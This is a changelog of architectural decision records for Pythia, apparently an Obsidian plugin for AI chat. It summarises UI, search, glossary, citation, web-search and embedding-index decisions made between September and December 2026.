# Pythia — Architectural Decision Records

*Last updated: 2026-12-23 — ADR-263 (the input can no longer be minimized).*

*Previously: 2026-12-23 — ADR-262 (conversation settings open inside the panel, and slide down to close).*

*Previously: 2026-12-23 — ADR-261 (Send is the right end of the input).*
*Previously, 2026-12-23 — ADR-260 (the selection toolbar reads the window the panel is in: Obsidian 1.16 gives a phone's sidebar its own).*
*Previously, 2026-10-21 — ADR-259 (the term note has a written contract with its outside readers, `contracts/GLOSSARY.md`, and cases Pythia and Nimbus both run).*

*Previously, 2026-10-16 — ADR-258 addendum: the iPhone freeze was a Vizardry canvas in sketch mode, not the tap and not Schreibstube. `attachTap` stays on its own merits.*

*Previously, 2026-10-16 — ADR-258 (a conversation row in the panel opens on the end of a touch and cancels the rest of it, so the tap does not fall through onto the chat the closing panel uncovers).*

*Previously: 2026-10-16 — ADR-257 addendum (review of PR #305: the gate moved from the panel into `SchreibstubeLink`, so it holds for every caller and every leaf; a deadline frees it; the palette modal and related mode drop their questions; a rebuild for the same text reuses its question; the answer re-reads the store).*

*Previously: 2026-10-16 — ADR-257 (one search-by-meaning question to Schreibstube at a time from the conversation panel; a newer one replaces a waiting one, a closed panel asks nothing more).*

*Previously: 2026-10-11 — ADR-256 (a note can ask to be sent whole with `pythia_full: true`; a web citation that matches no result of its answer is said in a Notice, not only in the debug log).*

*Previously: 2026-10-04 — ADR-255 (fork from favorites: a fork that carries a snapshot of the source's favorites summary in its own prompt block; the summary is regenerated first when its favorite fingerprint no longer matches; a newer source summary is offered on the fork's pill and taken only on ↻; marked in the navigator's fork tree and the conversation panel; addendum after the PR #290 review: × switches the snapshot off instead of deleting it, one painter for the banner line, a fork complete in its first write, the right leaf, no silent failures, a summary without fingerprint regenerated before forking; addendum 2: commands reveal their leaf, the world re-checked after the regenerate, one fork at a time, the answer language carried, a passage fork inherits the snapshot (`fromId`), the banner repainted by its owner, the new listeners owned by a RenderSlot).*

*Previously: 2026-10-01 — ADR-254 addendum (review of PR #284: a chart's body is masked in every painter's text model and refused by the selection rule; the remembered view is keyed by place and data; an ancestor owns its cards' view (`data-chart-view`), so a pin draws in its own view at once; the term skip narrowed to the body; the table framed by `decorateTables` and styled by the answer table's own selectors; the switch has a stable name and `aria-pressed`).*

*Previously: 2026-09-30 — ADR-253 (a note anchor is marked by its link, never by `==`: `anchorMarkup` writes the link alone, a started conversation's link carries `anchor=1` via `anchorDeepLink`; old `==` anchors still count and are not rewritten; the print copy still highlights).*

*Previously: 2026-09-30 — ADR-252 (a deleted conversation stays deleted: `deletedConversations` in data.json records id → deletedAt for every delete and eviction; applied after the ADR-133 merge to memory and disk alike, a copy edited after the delete kept; union-merged, 180 days, 5 000 records).*

*Previously: 2026-09-29 — ADR-251 (Schreibstube's API version 2: Pythia registers its conversations as one source among others, with a kind, labels, an icon, a link and incremental listing by a cursor of its own, and is read only once the person allows it in Schreibstube; hits carry `source` and `item`, and a score that is relevance against the kind's floor; the vault-context settings tell a Schreibstube that is loading from one that waits on the person).*

*Previously: 2026-09-29 — ADR-250 (answer citations: a template with `cite_answers: true` numbers the conversation's answers; the model cites `⟦cite:answer:n⟧`, Pythia resolves it, and a note gets a footnote linking the answer; records are made when a note is written and dropped when it is deleted; Retry and delete withheld on a cited answer; the delete dialog names linking notes).*

*Previously: 2026-09-29 — ADR-249 addendum (a link counts as a note anchor only when it points at a chapter or is wrapped in `==`: the inbox's old backlinks stay ordinary links and protect nothing — `isNoteAnchor`).*

*Previously: 2026-09-29 — ADR-249 (note anchors: a passage in a note linked to a conversation or a chapter by its `obsidian://pythia` address, painted with the fork's accent ink, previewed on hover, kept from eviction, and footnoted with the chapter's summary — in the note on request, in a print copy through `plugin.api`).*

*Previously: 2026-09-29 — ADR-248 (a diagram container is a block, so a theme that centres it cannot cut its left edge off; the floor comes from the drawing's smallest label, 11px).*

*Previously: 2026-09-29 — ADR-246/247 addendum (review of #269: a rewrite target's text and range are read together; a preset keeps the draft and waits for a free view; stage_text honours Stop and the offered write mode; a model-written Ablage item says so).*

*Previously: 2026-09-29 — ADR-246 (the Ablage: one item, filled by a selection or the `stage_text` tool, inserted by the user from the editor's context menu) and ADR-247 (rewrite presets on a selection in a note).*

*Previously: 2026-09-29 — ADR-245 (a Mermaid diagram is laid out with tighter spacing: less whitespace, same text size; display only).*

*Previously: 2026-09-29 — ADR-244 (the diagram floor is 0.9, Vizardry's: readability before fit, a wider diagram scrolls).*

*Previously: 2026-09-29 — ADR-243 (a diagram fills the column and shrinks to a readability floor instead of being pinned to its natural size: `--p-diag-w` / `--p-diag-floor`, Vizardry's SVG rule).*

*Previously: 2026-09-28 — ADR-242 (a Mermaid diagram in an answer is drawn at its natural size and scrolls: Pythia now targets the `div.mermaid` Obsidian actually produces, and leaves a Vizardry canvas to lay itself out).*

*Previously: 2026-09-28 — ADR-241 (the shortcut link: `obsidian://pythia?vault=…&new=true`, a checked and bounded `text`, waiting for the workspace, and a Links and shortcuts settings section).*

*Previously: 2026-09-28 — ADR-240 (whole-codebase quality and security review: 75 defects fixed; three new engineering principles — an await is a boundary in time, everything started has an owner that ends it, model and web output carry no authority).*

*Previously: 2026-09-27 — ADR-239 (a favorite becomes an `==…==` highlight in every note Pythia writes: `services/favoriteHighlights.ts`).*

*Previously: 2026-09-27 — ADR-238 (every note Pythia writes — the three note tools, Save to note, the archive — turns `⟦cite:…⟧` markers into Markdown footnotes; vault → wikilink, web → the fetched page; `stripCitationMarkers` removed).*

*Previously: 2026-09-27 — ADR-237 (the files Pythia's engine left in the plugin folder are removed at layout-ready: `removeLeftoverEngineFiles`; the model in Cache Storage is Schreibstube's too and is kept).*

*Previously: 2026-09-27 — ADR-236 addendum (D-65 closed: a chart the model writes as a block is held to `chartWorthDrawing` at commit, and a refused one becomes the table of its data — `commitAnswerCharts`).*

*Previously: 2026-09-27 — ADR-236 (a chart is named once — head row on screen, title in the PNG — and a new chart must be worth drawing: `chartWorthDrawing` at the `render_chart` door, slivers included; category labels shortened before thinned, closing D-66; D-65 stays open).*

*Previously: 2026-09-27 — ADR-235 ("Favorisieren" is a command, `favorite-selection`, by the toolbar's own rule and action, so a favorite can have a hotkey).*

*Previously: 2026-09-26 — ADR-234 addendum (Schreibstube also reads `term_<lang>`, offering a term's translations as words to avoid; offered, never applied).*

*Previously: 2026-09-26 — ADR-234 (the glossary folder has an outside reader: Schreibstube reads each term note as a concept and adds `schreibstubeAvoid`; Pythia keeps keys it does not own).*

*Previously: 2026-09-26 — ADR-233 (the settings' resume mode preselects the Resume dialog; new conversations start on full history — closes D-63).*

*Previously: 2026-09-26 — ADR-232 (*What Pythia sends*: a read-only dialog with the conversation's template, instructions, custom instructions, history and whole system prompt, opened from the header menu and the context box).*

*Previously: 2026-09-26 — ADR-231 (a resume mode reduces only the messages before the resume point, and the context box says how many are left out, with *Send full history*).*

*Previously: 2026-09-26 — ADR-230 (the web-search globe shows on · no key · auto · off, an auto-armed send keeps it lit for the whole answer, and its tooltip and search chips name the word that armed it).*

*Previously: 2026-09-26 — ADR-229 (auto-search fires on time-sensitive questions again, as well as on links — ADR-226 misread the user's decision; a date or cue word inside a [[note link]] no longer counts).*

*Previously: 2026-09-26 — ADR-228 (the rest of the Tavily review: research needs a key, news results carry their date, the recency line uses the local date, the result count is a whole number capped at 20, a link typed without `https://` counts, more private hosts are refused, internationalised top-level domains are accepted as filters, Anthropic tool errors carry `is_error`, the key is trimmed, a query is capped at 400 characters; parallel tool calls stay deferred as D-62).*

*Previously: 2026-09-26 — ADR-227 (a follow-up can read an earlier answer's source: its page addresses ride in that answer's history and the read allow-list admits them; a `)` inside a link is kept when balanced; a Tavily call gives up after 30 s).*

*Previously: 2026-09-26 — ADR-226 (web citations are numbered: `⟦cite:web:<n>⟧` opens that exact article; results come back as data, never re-read from text; a citation nothing fetched is dropped; auto-search arms only on a pasted link; five searches per answer; a rejected key or used-up plan says so; comparison runs get the same research rule and sources).*

*Previously: 2026-09-26 — ADR-225 (a comparison tab is an answer by its own id: a selection in a tab stars, links or pins that tab, never the kept answer; no Branch from a tab; a jump brings the tab up (`findAnswerEl`); Delete/Retry clean up the tabs' marks (`answerIds`) and Retry is withheld on an answer with tabs; a candidate carries `truncated` and `rewriteTarget`).*

*Previously: 2026-09-26 — ADR-224 (Pythia drops its own embedding engine: vault context asks Schreibstube's search by meaning for the notes that answer a turn and filters them by Pythia's folders and `pythia: false`; related conversations come from Schreibstube alone; without Schreibstube there is no vault context and no related list, and the search box finds titles; the embedding model, the vault and conversation indexes, the index-status row and the "Rebuild vault context index" command are removed; closes D-13, D-14, D-16, D-20, D-31…D-34, D-36, D-38, D-39, D-41…D-43).*

*Previously: 2026-09-26 — ADR-223 (the search box searches conversation titles; with Schreibstube installed and its search by meaning on, the conversations it finds by meaning join below them, and related conversations come from its model — Pythia hands its conversations over through Schreibstube's API; the TF-IDF body search, the note scope and auto-widening are removed).*

*Previously: 2026-09-26 — ADR-222 (the vault index gets a journal: an edit rewrites a file of the rows changed since the index was written — kilobytes, not the ~19 MB index — tied to its base by the base's `writtenAt`; the base is rewritten by a full sync, a takeover, or when the journal reaches 5 % of its rows (at least 50); closes D-35).*

*Previously: 2026-09-26 — ADR-221 addendum: a phone holding a desktop's index says so in the settings status row ("kept by your desktop, last written …"), and Build now takes it over: the UI-thread shortcut no longer returns on a complete index when forced, and a full sync signs the file when another kind of device had. The index header carries `writtenAt`.*

*Previously: 2026-09-26 — ADR-221 (a desktop catches its complete vault index up once per launch — only the notes whose content moved are embedded, and the model loads only if one did; a phone applies its edits to a desktop-kept index in memory and no longer rewrites the shared file, so the two devices stop overwriting each other's copy; the index records its `keeper`; closes D-61 in a different shape).*

*Previously: 2026-09-26 — ADR-220 (the note being written is held back from the vault index until it is left or quiet for 30 s; the watcher's flush is a real quiet window; edit batches share one write window, so typing no longer rewrites the ~19 MB index every two seconds — the cause of Obsidian reloading on the iPhone while editing, confirmed by switching vault context off).*

*Previously: 2026-09-25 — ADR-219 (a kept comparison keeps its tabs: Keep appends the chosen answer and stores the others on it as `Message.alternatives`, drawn as the card's own tab strip above the answer; "Use this answer" switches while it is still the last answer; no forks, old forks untouched; candidates now carry cost and note writes through a comparison).*

*Previously: 2026-09-25 — ADR-218 addendum (review): a rename burst is one scan (`RenameFollower`, 12.0 s → 39 ms for a 500-file folder, measured); nine path settings follow a rename too; a rename log in data.json is replayed after every load, so a stale copy from another device is put right; a turn that only wrote a note keeps its record (no text, Stop, or an error after the write); guards: the compiler refuses an unclassified field, and a test refuses a new `openLinkText` call; the chip loses its `[[ ]]`.*

*Previously: 2026-09-25 — ADR-218 (a note an answer wrote stays one tap away: the tool result hands the model a `[[path|name]]` link, links in the conversation open by what resolves and never create a note, the ✓ chip is recorded on the message as `noteWrites` and redrawn on every render, and a rename or move is followed in every stored vault path by `renameVaultPath`).*

*Previously: 2026-09-25 — ADR-217 addendum (review): `read_url` reads only a link the user gave or a result of this answer returned, verbatim, at most 5 per answer (`services/webReadScope.ts`); a URL with a user name or password is refused; the private-host guard no longer misses a trailing dot or an IPv4-mapped IPv6 address; the auto-arm rule is `wantsWeb` in `sendPolicy.ts`.*

*Previously: 2026-09-25 — ADR-217 (Tavily: optional `topic` / `time_range` / domain filters on `web_search`, validated by `services/tavilyArgs.ts`; a new research-gated `read_url` tool on Tavily /extract that refuses private hosts and names its 8 000-char cut; a pasted link auto-arms like a time cue).*

*Previously: 2026-09-25 — ADR-216 second addendum (the four low review findings: a pin's open/closed state is per conversation; a chart pin is named by the card's own rule; ↗'s finders are a Record the compiler checks; each pin body is owned by one child component, released on re-render).*

*Previously: 2026-09-25 — ADR-216 addendum (review): a pinned code block's fence can no longer be closed by the code inside it; a table cell is written back escaped, so it renders as what it showed; a pin that cannot render logs why and shows its text; ↗ is tested for every block kind).*

*Previously: 2026-09-25 — ADR-216 (a passage, code block, diagram, chart or table from an answer can be pinned to the top of the chat: a floating strip that collapses to one line, several pins one at a time, saved with the conversation as snapshots; every jump in the chat now lands clear of it).*

*Previously: 2026-09-25 — ADR-215 (a card that appears in the conversation is revealed whole once it is built; the write confirmation is revealed even to a user who has scrolled up, because the answer waits on it; the chat's scroll state is one `ChatScroll`).*

*Previously: 2026-09-25 — ADR-214 (a note, several notes or a folder dragged from the vault onto the composer attaches exactly as a `#` pick does — a chip where it was dropped; the drag is read from Obsidian's draggable and, failing that, its text, both validated; Obsidian's open-in-this-tab modifier keeps its meaning).*

*Previously: 2026-09-25 — ADR-213 (the composer is a contenteditable, so a note attached with `#` is a chip — the library icon and its name, deleted by one Backspace — while the field still reads as the text the textarea held: a chip is its `[[Name]]`; closes D-52).*

*Previously: 2026-09-25 — ADR-212 (a note from the vault carries the library icon however it arrived — attached, retrieved, cited, saved or linked in a sent message; the route is carried by style, not by a second glyph).*

*Previously: 2026-09-23 — ADR-211 (a note picked with `#` leaves its link in the composer where you put it; the link is matched by the literal text Pythia wrote, and the attachment follows it in both directions until the message is sent).*

*Previously: 2026-09-23 — ADR-210 (a chart is a fenced block Pythia draws itself, placed where the model paused to ask for it; the tool is the validating door onto the same block, and the PNG on the clipboard is the point of the whole thing).*

*Previously: 2026-09-23 — ADR-209 (the settings tab is organised by scope: one section holds what a conversation can override and says so on every row, a folder lives with the feature that writes to it, and `settings.ts` becomes a shell over one module per section).*

*Previously: 2026-09-22 — ADR-208 (a mute definition has two exits: name the sense you meant, or fork a conversation about the term and distil it back into its own section of the note).*

*Previously: 2026-09-22 — ADR-207 (a term is matched across the whole message body, and the words of a multi-word form may be joined any way — the English half of a German glossary is nearly all phrases).*

*Previously: 2026-09-22 — ADR-206 (a term's equivalent in another language is asked for rather than waited for, and the translation call backfills the entries written before it).*

*Previously: 2026-09-22 — ADR-205 (`main.ts` is wiring only: the embedding block, the vault watcher and the deep-link handler move out behind structural host seams, and what was untestable by design became tested).*

*Previously: 2026-09-22 — ADR-204 (the two embedding backends are one postMessage client and two ways to mount a model; the protocol gets its first tests).*

*Previously: 2026-09-22 — ADR-203 (whether a vault-index build runs is one pure decision: a failed load does not pause the index, the phone's short-circuit replays buffered edits, and the status line stops re-reading the index file).*

*Previously: 2026-09-22 — ADR-202 (switching apps on iOS: timeouts count only visible time, a build killed in the background is not a crash, and a phone releases the idle model and preloads it ahead of need).*

*Previously: 2026-09-22 — ADR-201 (review fixes to ADR-199/200: a shared index row is reused only by a device that would have produced it; a paused session reports paused whatever the file says; a stored variant id is refused; the model load is its own status).*

*Previously: 2026-09-22 — ADR-200 (a phone runs the multilingual model with its vocabulary cut to Latin script — the same vectors, a third of the memory — and shares the desktop's index; closes D-40).*

*Previously: 2026-09-22 — ADR-199 (a phone embeds with the English model whatever the setting says, out of memory ends the backend chain, a build the OS killed twice waits for the user, and the settings tab shows the index's real state).*

*Previously: 2026-09-22 — ADR-196 addendum (`touch-action: manipulation` on the role base: Obsidian exempts its own controls from iOS's double-tap wait through `.is-clickable`/`.clickable-icon`, and a button built here is neither).*

*Previously: 2026-09-22 — ADR-198 (a search field's boundary is a control's boundary: `--background-modifier-border` drew the conversation search row at 1.23:1, where 3:1 is the bar, so the row's rule is now mixed from `--text-normal` at a measured percentage per mode and focus thickens it to the accent).*

*Previously: 2026-09-20 — ADR-197 (the extensions align on a design and implement it separately; `kit/` and every cross-repo guard are withdrawn, and ADR-194/196 are amended to match).*

*Previously: 2026-09-20 — ADR-195 (the plugin icon inherits Obsidian's stroke width instead of pinning `stroke-width="2"`, which the group's scale() turned into 8.33% of the icon against core's 7.29%; amends ADR-164).*
*Previously: 2026-09-20 — ADR-194 (the highlighter stroke is the family's: Klartext is the baseline, its `kit/highlight.css` is copied in, the pen is shared and only the ink differs; supersedes ADR-090).*

*Previously: 2026-09-20 — ADR-193 (one icon per source type: a reference leads with the icon of the toolbar control that brings it in — file-text, library, layout-template, globe, save, pencil-line — replacing `[[ ]]`, and the trailing `↗`; link colours are Obsidian's link tokens).*

*Previously: 2026-09-20 — ADR-192 (one accordion: the context inspector and the summary cards are built by `ui/accordion.ts` and styled by one `.p-acc` rule set; the header is a keyboard-reachable `<button>` with `aria-expanded`).*

*Previously: 2026-09-20 — ADR-191 (one glyph for regenerate: `refresh-cw` from `ui/icons.ts` on all six controls, the summary card flags an outdated summary like the anchors, and an empty definition reply is reported).*

*Previously: 2026-09-20 — ADR-190 (Obsidian's button rules, measured: read from the installed app.css, ten rules reach a Pythia button, and ADR-188's role base let four of them through — every text button took Obsidian's input height; now checked by a sentinel test and a drift script).*

*Previously: 2026-09-20 — ADR-189 (the anchor summaries are shown in full again: the five-line fold ADR-141 added to the fork and merge anchors is removed from both; the prompt contract stays).*

*Previously: 2026-09-20 — ADR-188 (one look per button role: every Pythia button carries `pb` + one of nine roles, the look lives in one block of `styles.css`, hover is "soft neutral", and a test fails when a button is created without a role).*

*Previously: 2026-09-19 — ADR-187 (Send works from the keyboard and reads on hover: the shortcut moves into the view's own keymap scope, ahead of Obsidian's Mod+Enter hotkey, and every Send state out-ranks core's button hover).*

*Previously: 2026-09-19 — ADR-186 (rename by hand, or rename with AI in one tap: the ↻ leaves the inline editor for a trailing action on the menu's rename row, applies without the editor, names what the conversation became — summary plus the last exchange — and the editor takes exactly the title's box).*

*Previously: 2026-09-18 — ADR-185 (hiding `process` was not enough, and the chain would not say why: the Worker prelude gains a lexical `const process = void 0` beside its two property operations, which a locked-down global defeats through their own `catch` — and the fallback chain now reports WHY each backend failed, not only which one won).*

*Previously: 2026-09-18 — ADR-184 (an index records what it is and whether it finished: partial persistence made "has rows" stop meaning "is built", a scope change now rebuilds, mid-build edits are replayed, and the live scope is re-checked where the text would leave the vault).*

*Previously: 2026-09-18 — ADR-183 (an auto-retrieved note is not an attached one: its own excerpt budget, none of the attach-a-note warnings, a `pythia: false` opt-out per note, the retrieval query carries the previous answer, and the index cap keeps the notes you actually work in).*

*Previously: 2026-09-18 — ADR-182 (embedding never ran off the UI thread on desktop, and a build that could not finish in one sitting produced nothing: `process` is hidden from the Worker so transformers.js stops binding onnxruntime-node, chunks embed in batches sized to the model's own token window, and the index persists every 25 notes instead of once at the end).*

*Previously: 2026-09-18 — ADR-181 (the prompt optimizer suggests a model: the model rates the task, Pythia picks the cheapest adequate model of the preferred provider, offered as a chip beside Send and applied to one send only).*

*Previously: 2026-09-18 — ADR-180 (what each provider is sent is decided by the model, not by the SDK's types: Mistral gets `reasoning_effort` only on adjustable-reasoning models and only as `none`/`high`; OpenAI reasoning models get a real system message).*

*Previously: 2026-09-18 — ADR-179 addendum (the first curation from the catalog issue: three deprecated OpenAI models hidden, five models added; `contextWindow` is the input-side limit where the provider caps the prompt separately).*

*Previously: 2026-09-18 — ADR-179 (the model catalog is checked against models.dev weekly: context windows are rewritten for a PR like prices; new and deprecated models are reported in one standing issue and never applied by the script).*

*Previously: 2026-09-18 — ADR-178 (rewriting a passage of a note from the conversation: the user captures the range, the model proposes, and the write is a separate step that verifies the passage is still there).*

*Previously: 2026-09-18 — ADR-177 (a template applied to a running conversation is a one-shot: it shapes the next answer through a snapshot layer and is then spent, instead of overwriting nine conversation fields permanently).*

*Previously: 2026-09-18 — ADR-176 (a shared label is not a shared number: the strict/balanced/loose type is renamed `SimilarityPreset`, so nothing implies the measured related-conversation floors also govern the unmeasured vault-retrieval ones).*

*Previously: 2026-09-18 — ADR-175 (Enter writes a line break in the composer; Cmd/Ctrl+Enter sends: a prompt is a draft, and the unmodified key now carries the recoverable outcome).*

*Previously: 2026-09-18 — ADR-174 (the limit is measured in bytes, and the list is paged: the cap's default was never measured — 450 now, with a data.json size readout and a warning past 25 MB — and the browse listing draws 50 rows with the forks indexed once instead of a filter per row).*

*Previously: 2026-09-18 — ADR-173 (the delete dialog offers the archive: Archive · Delete · Cancel, a choice at the one moment anyone knows whether this conversation mattered, fail-closed like the automatic archive).*

*Previously: 2026-09-18 — ADR-172 (the limit archives before it deletes, and "no limit" is an empty box: eviction now writes each conversation to a vault note first and keeps any whose note fails, and the magic 0 leaves the settings field).*

*Previously: 2026-09-18 — ADR-171 (a number being typed is not a setting, and lowering the conversation cap is a deletion: per-keystroke commits meant lowering the limit from 200 to 0 stored 20 and then 2 on the way, and `persist()` evicted on every write — so a settings keystroke deleted every conversation without a favorite).*

*Previously: 2026-09-17 — ADR-170 (the search panel's cost stops scaling with the vault: the match snippet was 99% of a keystroke — 398ms at 500 conversations — because it re-tokenized every line for every rendered row, and the result list was uncapped; plus three defects found reviewing ADR-169's own diff).*

*Previously: 2026-09-17 — ADR-169 (the related-conversations floors are measured, per model, and the index warms in the background: the shipping 0.35 sat BELOW the median score of a random pair, two hypotheses were refuted by the measurement, and a cold first click costs ~19 minutes on a 200-conversation vault).*

*Previously: 2026-09-17 — ADR-168 (search matches by degree, and widens along the note dimension: one graded matching rule finds German compounds and longer-typed forms, a relevance floor keeps the loosened rule from returning the corpus, `note:` searches the notes a conversation attached or cited, and an automatic widening always says so).*

*Previously: 2026-09-16 — ADR-167 (the strip under the composer, measured in the running app: Obsidian pads every `.view-content` at (0,2,0), a theme added a phone-drawer reserve, and Obsidian's floating-nav fade painted the result; plus the two things that exemption uncovered — the composer's desktop clearance and a keyboard lift that reads Obsidian's own `--keyboard-height`).*

*Previously: 2026-09-16 — ADR-166 (glossary definitions read in the conversation's language: translated on open, cached in the term note per language, invalidated by a hash of the definition; under AUTO new definitions follow the passage's language).*

*Previously: 2026-09-16 — ADR-165 (the header shows what every answer is sent with: model | effort | language, resolved, tinted when set for this conversation, each changeable in one tap; rename and copy link move into a menu).*

*Previously: 2026-09-16 — ADR-164 (the plugin's own icon: one registered mark for every entry point, drawn to Lucide's rules so it reads as native; `bot` retired).*

*Previously: 2026-09-16 — ADR-163 (the cost of an answer is an estimate from a date-stamped table, shown where the tokens already are; addenda: the cost is snapshotted on the message at generation; prices come from models.dev through a weekly pull request, never a fetch; off by default; no price table and no per-user overrides in the settings — the toggle and a disclaimer naming models.dev). `≈ $0.012` follows the token counts on every assistant turn label, computed at render time from `models/modelPricing.ts`; a running total per conversation sits in the history panel; the next-send token estimate beside Send is removed. Off-switch in settings.*

*Previously: 2026-09-16 — ADR-162 (a cut-off reply says so, and the token rule lives in one place). Both providers report why a stream stopped; Pythia mapped `max_tokens`/`length` to "done" and the user saw a finished-looking answer. Now `Message.truncated` is persisted, a recovery card under the answer offers Continue / Retry with a raised limit / Compare, an empty reasoning reply says its budget went on thinking, and one pure `maxTokensAdvice` drives the settings-modal advice line, the warning beside Send and the card. Model rows carry speed · depth · cost tiers.*

*Previously: 2026-09-16 — ADR-161 (the second review: one implementation per interaction, pay for the keystroke, inherited stays inherited). 56 fixes across the UI controllers, settings surfaces, embedding layer and CSS — the parts the first review had only skimmed. Four popovers shared one latent leak (a deferred `document` listener added after the surface had already closed), now `ui/outsideDismiss.ts` with a lint rule confining raw document listeners; the conversation panel and the `#` picker re-tokenized their whole corpus on every keystroke, now cached; every typed settings character rewrote `data.json`, now debounced; the conversation modal pinned untouched temperature/max-tokens on Save; four summary paths still swallowed an empty result despite ADR-158; a truncated embedding index broke every later query; a term with a sanitized file name lost its real name. +18 tests (967 across 60 files).*

*Previously: 2026-09-16 — ADR-160 (compare models on the last exchange; the conversation ends with the user turn while it is pending). Long-press on the last user bubble gains **⇄ Compare**: the prompt is re-run on a picked model, sequentially, into a card with one tab per model. **Keep this answer** makes that tab the assistant turn and every other tab a fork named `<conversation> · <Model>`, branched from the kept message; sending is blocked until one is kept. The invariant that makes it simple: the original answer leaves `messages` and becomes candidate 0, so the send path needs no change and history never holds two answers to one prompt. Pure logic in `services/comparison.ts` (+22 tests), card in `ui/ComparisonController.ts`, the gesture and its bar extracted to `ui/ExchangeActionsController.ts` (sidebar.ts 1853 → 1763). 949 tests across 59 files.*

*Previously: 2026-09-16 — ADR-159 (validate at the boundary, and let the tooling say no). A whole-codebase quality and security review landed 55 fixes in five commits. The pattern behind most of them was the same: a value crossed a trust boundary — data.json, a template's frontmatter, a model's tool-call arguments, a file name — and was used as if it had been checked. `mergeSettings` and `parseConversations` now validate every field; `create_note` can no longer overwrite; malformed tool arguments go back to the model as an error instead of executing on `{}`; the SDKs' hidden retries are off; dates are local; deep links carry the vault. The second pattern was rules that lived only in prose: `strict`, `noUnusedLocals`, `eqeqeq`, and lint rules for `toLocaleDateString` and `innerHTML` now enforce what CLAUDE.md asks for. +46 tests (926 across 58 files).*

*Previously: 2026-09-15 — ADR-158 (a response is a list of blocks, and "" is not a diagnosis). The favorites summary ran and showed no card. `AnthropicService.callUtility` read `response.content[0]` and returned `""` unless that one block was text — but **a response is a list, and with extended thinking the first block is `thinking`**. It hit the favorites summary because that is one of only three utility calls that run on the *conversation's* model rather than the fast model, and the reporter is on Opus 5 at high effort. It was invisible because `callUtility` returns `""` for both "no text" and "it failed", and the callers read `""` as "nothing to show" and said nothing. Now every text block is collected (same fix on Mistral, whose chunk-list case had the identical hole), and an empty result reports itself. **The bug is old; what changed is how often a thinking block leads.** +5 tests (880).

*Previously, 2026-09-15 — ADR-157 (marks nest; the innermost one owns the tap). Only one direction was blocked: `findRange`/`paintRange` already ignore element boundaries, but `repaintTerms` skipped text inside `.p-highlight`/`.p-fork-origin`/`.p-merge-link`, so **favoriting a passage silently un-marked every term in it**. The exclusion's stated reason — overlapping wrappers to untangle — was wrong: terms paint last, so they *nest* inside, and each unwrapper targets its own class. Terms may now nest (only term-in-term is still refused), `normalize()` rejoins text split by an unwrap so a term straddling the seam still matches, and **the innermost mark owns the tap**, replacing a fixed type order that had never actually fired and left a visible term mark doing nothing inside a fork. Also fixes an ADR-151 bug: the tap lookup asked for `.p-term` only, so person marks were painted and dead. Resolution extracted to `ui/markTap.ts`. +19 tests (875).*

*Previously, 2026-09-15 — ADR-156 (the glossary anchor goes where the fork anchor goes). Fork and merge call `lastMark.after(anchor)`; the glossary called `block.after(anchor)`, so the definition appeared at the end of the term's paragraph instead of beside the term. The original reasoning — a block spliced into a sentence reflows the text — is true and does not survive: fork and merge pay the same price, so the paragraph version bought "reflow somewhere else", and somewhere else is worse, because **in a long paragraph the card lands far from the word that opened it**. A term also repeats, so several marked words would all open their card in the same place. ADR-138 already said the cards are one component differing only in the left rule's stroke; **where a card appears is part of being that component**. +5 tests (858) in a new suite — the anchor had no coverage at all, which is how the divergence hid behind an ADR claiming they were identical.*

*Previously, 2026-09-15 — ADR-155 (a segmented control's fill is state, not decoration). Selecting an effort level left the segment grey until the sheet was scrolled. **A cascade error cannot be fixed by scrolling** — scrolling forces a composite, so the class was already right and the pixel was not. Two mechanisms: the fill was `transition`ed, and on iOS WebKit a background-color transition started from a class toggle in a touch handler may not paint until the next composite (aggravated by the group's `overflow: hidden` + `border-radius` clip); and `:hover` was unconditional, so iOS's sticky hover left `--background-modifier-hover` on the segment just tapped — a second grey reading as "selected". The transition is gone (a selection must be true at the moment of the tap) and `:hover` is now behind `@media (hover: hover)`, the line this codebase already draws twice. Reasoned, not reproduced: no iOS here.*

*Previously, 2026-09-15 — ADR-154 (the on-accent label is pure black or white, and says so twice). The Send button rendered a dark label on the accent fill. The mechanism was already wired correctly, so the question was why a working mechanism produces a dark label — and there are two candidates, both now closed. **The value:** `readableOnAccent` was allowed to keep a theme's `--text-on-accent` whenever it cleared AA, but black and white are the two highest-contrast choices against any colour, so deferring to a token can only lower contrast; it now gets `[]` and returns `#ffffff`/`#000000`. **The property:** these buttons are `all: unset`, `all` resolves the *inherited* `-webkit-text-fill-color` to `inherit`, and **WebKit reads that in preference to `color`** — so the `color:` line never got a say on iOS. All four on-accent rules now restate it. The contrast half is unit-tested; the WebKit half is reasoned, not reproduced. +7 tests (853).*

*Previously, 2026-09-15 — ADR-153 (run-in labels in the sources row; no wikilink brackets). A screenshot with nineteen web citations showed the `WEB` row wrapping to five lines with only the first starting at the label column. Not a tuning problem: `.p-sources-row` is `flex-wrap: wrap`, and **a wrapped flex line starts at the container edge, not under the first item** — there is no hanging indent in flex, so the 54px could only ever align each row's first line while charging 54px of a ~300px sidebar for all of them. Replaced with a run-in `Web:` prefix. The `[[ ]]` brackets go with it: the label now says the name is a note, so the brackets repeat it and cost four characters on the row that just ran out of width; the affordance survives as accent colour + hover underline. The context inspector keeps its brackets — it has no label. +4 tests (846).*

*Previously, 2026-09-15 — ADR-152 (two regressions in the conversation panel's search row). The clear ✕ was most likely WebKit's native one, removed by ADR-108's `-webkit-appearance: none` reset — so an explicit control was built rather than unpicking a reset that exists for a good reason. And ADR-107's auto-focus raises the iOS keyboard on open, which **overlays** the webview and puts the last conversations underneath; auto-focus is a keyboard affordance and is now desktop-only. The panel's existing inset fix turned out to be a hand-rolled copy of `ui/keyboardInset.ts` that had dropped `MIN_KEYBOARD_INSET`, so it padded the list at rest too — replaced with the shared, tested `keyboardOverlap`/`watchViewport`. Both fixes are kept: the focus change removes the unbidden keyboard, the inset handles the wanted one. +3 tests (842).*

*Previously, 2026-09-15 — ADR-151 (people are glossary entries). "Highlight a name and see who they are in every later conversation" is ADR-136 with a different noun, so `GlossaryEntry.kind` is `"term" | "person"` and everything is shared: folder format, merge rule, theme property, anchor, and **one index** — people and terms match in a single alternation. Only three things differ: the folder, the resolver, and the mark (solid underline where a term is dotted; the anchor adds a `double` left rule to the existing series). The prompt differs most: `describePerson` leads with what the passage establishes and is told to say it does not know rather than guess, because a person the model has never met is the normal case in a working vault. Vault-first-then-model-knowledge was the user's call with the risk stated; generated entries carry `source: model` visibly. The duplicated selection rule became `ui/entitySelection.ts`. +16 tests (839).*

